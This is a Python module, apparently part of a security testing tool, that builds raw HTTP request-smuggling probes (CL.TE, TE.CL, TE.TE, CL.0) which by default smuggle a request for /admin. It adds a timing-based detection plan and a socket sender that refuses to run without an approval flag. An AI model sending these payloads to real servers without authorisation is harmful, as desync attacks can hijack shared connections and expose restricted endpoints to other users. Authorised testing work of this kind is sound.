"""HTTP request-smuggling builders (Phase 4) — protocol-level.

Builds the raw CL.TE / TE.CL / TE.TE / CL.0 probe requests and the differential
detection plan. The RAW REQUEST CONSTRUCTION and classification are pure and
unit-tested here. SENDING them requires a dedicated low-level (socket) transport
with controlled connection handling, and smuggling tests MUST be explicitly
approved (they can affect shared backend connections / other users), so the
socket send is left as a guarded seam — never run unapproved.
"""
from __future__ import annotations

CRLF = "\r\n"


def _req(method, path, host, headers: list[tuple[str, str]], body: str) -> str:
    lines = [f"{method} {path} HTTP/1.1", f"Host: {host}"]
    lines += [f"{k}: {v}" for k, v in headers]
    return CRLF.join(lines) + CRLF + CRLF + body


def cl_te(host: str, path: str = "/", smuggled: str = "GET /admin HTTP/1.1") -> str:
    """CL.TE: front-end uses Content-Length, back-end uses Transfer-Encoding."""
    body = "0" + CRLF + CRLF + smuggled + CRLF + "X-Ignore: x"
    return _req("POST", path, host,
                [("Content-Length", str(len(body.split(CRLF, 1)[0]) + 2)),
                 ("Transfer-Encoding", "chunked")], body)


def te_cl(host: str, path: str = "/", smuggled: str = "GET /admin HTTP/1.1") -> str:
    """TE.CL: front-end uses Transfer-Encoding, back-end uses Content-Length."""
    chunk = smuggled + CRLF
    body = f"{len(chunk):x}" + CRLF + chunk + "0" + CRLF + CRLF
    return _req("POST", path, host,
                [("Content-Length", "4"), ("Transfer-Encoding", "chunked")], body)


def te_te(host: str, path: str = "/", smuggled: str = "GET /admin HTTP/1.1") -> str:
    """TE.TE: obfuscated Transfer-Encoding to desync which end honors it."""
    chunk = smuggled + CRLF
    body = f"{len(chunk):x}" + CRLF + chunk + "0" + CRLF + CRLF
    return _req("POST", path, host,
                [("Content-Length", "4"),
                 ("Transfer-Encoding", "chunked"),
                 ("Transfer-Encoding", " xchunked")], body)


def cl_0(host: str, path: str = "/", smuggled: str = "GET /admin HTTP/1.1") -> str:
    """CL.0: back-end ignores the body; front-end forwards it as a new request."""
    body = smuggled + CRLF + "Host: " + host + CRLF + CRLF
    return _req("POST", path, host, [("Content-Length", str(len(body)))], body)


VARIANTS = {"CL.TE": cl_te, "TE.CL": te_cl, "TE.TE": te_te, "CL.0": cl_0}


def build_all(host: str, path: str = "/") -> dict[str, str]:
    return {name: fn(host, path) for name, fn in VARIANTS.items()}


def detection_plan() -> list[str]:
    """How to confirm safely (timing + self-request differential only)."""
    return [
        "Baseline the normal response time for the endpoint.",
        "Send the smuggling probe; a desync shows as a delayed/short next response"
        " or a self-request differential — timing + self-request only.",
        "NEVER smuggle a request that affects another user; stop at the differential proof.",
    ]


def send_raw(host: str, port: int, raw: str, approved: bool = False, timeout: float = 10.0):
    """Guarded socket send. Refuses unless explicitly approved (smuggling can
    affect shared connections). Returns the raw response or raises."""
    if not approved:
        raise PermissionError("smuggling send requires explicit per-test approval")
    import socket
    import ssl
    sock = socket.create_connection((host, port), timeout=timeout)
    if port == 443:
        sock = ssl.create_default_context().wrap_socket(sock, server_hostname=host)
    try:
        sock.sendall(raw.encode())
        chunks = []
        sock.settimeout(timeout)
        try:
            while True:
                b = sock.recv(4096)
                if not b:
                    break
                chunks.append(b)
        except Exception:
            pass
        return b"".join(chunks).decode("utf-8", "replace")
    finally:
        sock.close()
